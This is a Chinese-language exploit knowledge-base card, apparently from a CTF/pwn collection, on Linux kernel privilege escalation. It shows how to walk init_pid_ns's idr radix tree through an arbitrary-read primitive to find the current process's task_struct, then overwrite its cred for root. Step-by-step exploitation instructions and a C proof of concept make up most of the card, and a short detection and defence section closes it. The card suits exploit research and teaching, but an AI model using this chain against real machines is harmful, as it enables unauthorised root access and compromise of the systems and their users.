---
id: binary-pwn-kernel-init-pid-ns-idr-radix-tree-task-struct-lookup
title: 内核任意读下复刻 find_task_by_pid_ns：从 init_pid_ns 的 idr/radix tree 按 pid 下钻 xa_node.shift/slots 取 struct pid，再经 pid->tasks hlist 与 pid_links 反推 task_struct
type: scenario
domain: binary
path: binary/pwn/kernel
technique: init-pid-ns-idr-radix-tree-pid-links-task-struct-lookup
tags:
- linux-kernel
- pwn
- task-struct
- pid-namespace
- idr
- radix-tree
- arbitrary-read
- exploit-post
- credential
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1190
  verified_at: '2026-12-13T21:42:57+08:00'
  notes: 已对照原文全文与2张图片核对：find_task_by_pid_ns调用链、idr/radix tree下钻与pid_links偏移均与原文及调试输出一致；结构偏移需按目标内核校准
url: /docs/binary/pwn/kernel/binary-pwn-kernel-init-pid-ns-idr-radix-tree-task-struct-lookup/
draft: false
kb_aliases:
- init_pid_ns
- find_task_by_pid_ns
- find_pid_ns
- idr_find
- radix_tree_lookup
- xa_node shift slots
- pid_task
- pid->tasks hlist
- pid_links 反推 task_struct
- 通过 pid 定位 task_struct
---

## 一句话结论

在内核任意读已经成立且知道 `init_pid_ns` 地址时，可以完全模拟内核 `find_task_by_pid_ns` 的查找过程：读 `init_pid_ns.idr.idr_rt` 的 `xa_head` 根指针，按 `pid - idr_base` 的位段和每层 `xa_node.shift` 在 `slots[]` 中逐层下钻到 `struct pid *`；再读 `pid->tasks[PIDTYPE_PID].first` 得到进程 hlist 首节点（其值就是 `task_struct.pid_links[0]` 的地址），减去 `pid_links[0]` 在 task_struct 中的偏移即得当前进程的 `task_struct`。这条路径结果确定、不依赖 comm 唯一性、也不需要 `current_task`/`per_cpu_offset`，多核机器同样可用，拿到 task 后即可读 `cred` 交给任意写完成提权。

## 原理

- **内核按 pid 找任务的调用链**：`find_task_by_pid_ns(nr, ns)` → `pid_task(find_pid_ns(nr, ns), PIDTYPE_PID)`；`find_pid_ns` → `idr_find(&ns->idr, nr)`；`idr_find` → `radix_tree_lookup(&idr->idr_rt, id - idr->idr_base)`。整条链只做内存读取，没有任何特权操作，因此有任意读就能在用户态逐步复刻。
- **结构布局**：`struct idr { struct radix_tree_root idr_rt; unsigned int idr_base; unsigned int idr_next; }`；`struct radix_tree_root { spinlock_t xa_lock; gfp_t xa_flags; struct xa_node __rcu *xa_head; }`，即根指针 `xa_head` 在 `idr_rt+0x8`，`idr_base` 在 `idr_rt+0x10` 附近（探针内核 5.5 默认配置实测如此，偏移需按目标版本核对）。`xa_head` 若为内部节点则带 `RADIX_TREE_INTERNAL_NODE`（值 2）标记。
- **radix tree 下钻算法**：`__radix_tree_lookup` 从 `root->xa_head` 开始，只要 node 是内部节点就循环：`parent = entry_to_node(node)`（清掉低 2 位标记）；`offset = (index >> parent->shift) & 0x3f`（`RADIX_TREE_MAP_MASK`）；`node = parent->slots[offset]`；当 `parent->shift == 0` 时说明已到叶子层，退出循环，此时 `node` 就是索引对应的值（这里是 `struct pid *`）。`struct xa_node` 中四个 u8（shift/offset/count/nr_values）在偏移 0，`parent` 在 0x8，`array` 在 0x10，list/rcu 联合在 0x18，`slots[64]` 在 0x28。
- **pid 到 task_struct**：`PIDTYPE_PID = 0`，`struct pid` 开头是 `refcount_t count`（4 字节）+ `unsigned int level`（4 字节），`tasks[PIDTYPE_MAX]` 从 `pid+0x8` 开始。`pid_task` 取 `first = pid->tasks[0].first`，再 `hlist_entry(first, struct task_struct, pid_links[0])`，即 `task_struct = first - offsetof(task_struct, pid_links[0])`（探针内核默认配置为 0x500）。成立的原因：`task_struct.pid_links[PIDTYPE_PID]` 是内嵌在 task_struct 里的 hlist_node，进程加入 pid 的哈希/链表时，`struct pid` 的 `tasks[]` 数组头挂的正是这个内嵌节点，因此 hlist 首节点的地址天然等于 `task + 0x500`。
- **为什么值得用**：相比扫描整片内存找 `comm`，本方法一次确定命中、不要求进程名唯一、不需要恢复 `page_offset_base`/`vmemmap`；相比 `per_cpu_offset + current_task`，它不要求单核，也不会因为进程迁移或读取到其它 CPU 的 current 而误判/崩溃。
- **调试观察（探针内核）**：`xa_head` 带标记为 `...6d2`，清标记后父节点 shift=0x6、offset=0x1（pid=110，110>>6=1）；下一层 shift=0、offset=0x2e（110&0x3f=46），叶子为 `struct pid`；`pid->tasks[0].first = task+0x500`，读 task 的 comm 与自身进程名一致、cred 指针可继续用于提权，最终拿到 root。
- **失败与安全边界**：任意读实现对无效地址的容错不同——把 `map->btf` 指向未映射地址再触发 `BPF_OBJ_GET_INFO_BY_FD` 可能直接 oops，因此下钻前应尽量用已泄露的合法指针逐层前进，并对每层读出值做规范性校验（canonical 地址、位于内核直接映射区或 slab 区）。

## 触发条件

- 已有内核任意读原语（例如伪造 `bpf_map->btf` 后经 `BPF_OBJ_GET_INFO_BY_FD` 每次读 4 字节），以及用于最终改写 `cred` 的任意写原语。
- 已知 `init_pid_ns` 地址：可通过 `__ksymtab` 运行时扫描、kallsyms 泄露或其它信息泄露获得。
- 已知目标内核的结构偏移：`pid_namespace.idr`、`idr.idr_rt.xa_head/idr_base`、`xa_node.shift/slots`、`pid.tasks`、`task_struct.pid_links[0]`、`task_struct.cred`（随内核版本与编译配置变化，必须按 vmlinux 或调试校准）。
- 进程在 `init_pid_ns` 命名空间中可见时，`nr` 就是 `getpid()`；若进程位于容器等子 pid namespace，`init_pid_ns` 视角的 pid 号与其 `getpid()` 不同，需要从 `/proc` 或 task 结构反查全局 pid。

## 利用步骤

1. 泄露 kernel base，并按需定位 `init_pid_ns`（如用 `__ksymtab` 相对偏移扫描，见关联卡）；`nr = getpid()`。
2. 读 idr：`root = arb_read64(init_pid_ns + IDR_XA_HEAD_OFF)`；`base = arb_read32(init_pid_ns + IDR_BASE_OFF)`；`index = nr - base`。
3. 下钻：`node = root`；`while (node & 2) { parent = node & ~2ULL; shift = arb_read8(parent); off = (index >> shift) & 0x3f; node = arb_read64(parent + 0x28 + off*8); if (shift == 0) break; }`，循环结束得到 `pid = node`。
4. `first = arb_read64(pid + 0x8)`（`pid->tasks[0].first`）；若 first 为 0 说明该 pid 不在命名空间；`task = first - PID_LINKS_OFF`（0x500）。
5. 校验：读 `task->pid`/`task->tgid`（偏移按版本）应等于 `nr`，或读 `task->comm` 与自身进程名一致，确认命中。
6. 读 `task->cred` 指针，再按任意写原语把 cred 的 uid/gid/euid/egid/fsuid/fsgid 等字段清零（或把 `cred`/`real_cred` 指针替换为 `init_cred`），返回 shell 验证 `getuid()==0`。

## PoC

```c
/* 每步 arb_read32/64 由具体的任意读原语提供（例如 map->btf 伪造 + bpf_obj_get_info_by_fd） */
uint64_t init_pid_ns = ksym_lookup("init_pid_ns");   /* 见关联的 ksymtab 扫描卡 */
uint32_t nr = getpid();

uint64_t root  = arb_read64(init_pid_ns + IDR_RT_OFF + 0x8);   /* idr.idr_rt.xa_head */
uint32_t base  = arb_read32(init_pid_ns + IDR_RT_OFF + 0x10);  /* idr.idr_base */
uint64_t index = (uint32_t)(nr - base);

uint64_t node = root;
while (node & 2) {                    /* RADIX_TREE_INTERNAL_NODE */
    uint64_t parent = node & ~2ULL;
    uint8_t  shift  = arb_read8(parent + 0x0);                  /* xa_node.shift */
    unsigned off    = (index >> shift) & 0x3f;                  /* RADIX_TREE_MAP_MASK */
    node = arb_read64(parent + 0x28 + (uint64_t)off * 8);       /* xa_node.slots[off] */
    if (shift == 0) break;
}
uint64_t pid  = node;
uint64_t first = arb_read64(pid + 0x8);           /* pid->tasks[PIDTYPE_PID].first */
uint64_t task  = first - 0x500;                   /* container_of(first, task_struct, pid_links[0]) */

uint64_t cred = arb_read64(task + CRED_OFF);
/* arb_write32(cred + 4, 0); ... 或把 task 的 cred/real_cred 换成 init_cred */
```

## 变体与关联

- 变体（单核捷径）：在单核机器上可用 `per_cpu_offset + current_task` 找到当前 CPU 的 `task_struct`，读其 `comm` 与自身进程名匹配确认；该方法在多核/进程迁移时会误读甚至崩溃，且原文指出其有小概率 crash，因此仅作兜底。
- 变体（无需 pid 结构的扫描法）：若没有 `init_pid_ns` 或偏移不确定，可用 `prctl(PR_SET_NAME)` 标记 comm 后扫描物理内存定位 task_struct，见关联卡。
- 关联：[[binary-pwn-kernel-ksymtab-kstrtab-string-scan-data-symbol-locate]]（运行时定位 `init_pid_ns`）、[[binary-pwn-kernel-cve-2021-3490-ebpf-alu32-bitwise-bounds-lpe]]（`bpf_map->btf` 4 字节任意读与 `map_push_elem` 任意写的完整实现）、[[binary-pwn-kernel-ebpf-verifier-inconsistent-register-arbitrary-rw]]（eBPF 越界到任意读写通用链）、[[binary-pwn-kernel-task-struct-comm-scan-init-cred-lpe]]（comm 扫描 + init_cred 覆写替代路线）。
- 边界：旧内核 `idr` 基于 `radix_tree_root`，新内核为 `xarray`，内部节点标记值相同（2）且 `xa_node` 布局一致，但根结构与 `idr_base` 偏移会变；不同编译配置下 `pid_links`/`cred` 偏移变化；子 pid namespace 中获取 init-ns pid 号需要额外步骤。

## 检测与防御

- 检测：非特权进程高频 `BPF_OBJ_GET_INFO_BY_FD`/异常 eBPF 加载、`bpf_map->btf` 指针被改写；内核 oops 落在 `bpf_map_get_info_by_fd`/btf 或 pid/radix 相关路径；进程 cred 字段被清零。
- 防御：升级并修复对应 eBPF 漏洞，设置 `kernel.unprivileged_bpf_disabled=2` 且仅授予可信进程 `CAP_BPF`；开启 `CONFIG_DEBUG_CREDENTIALS` 与 cred 相关 LSM 审计；根本措施是消除任意读写原语——只要任意读成立，本查找路径本身无法单独加固（结构信息均可读）。
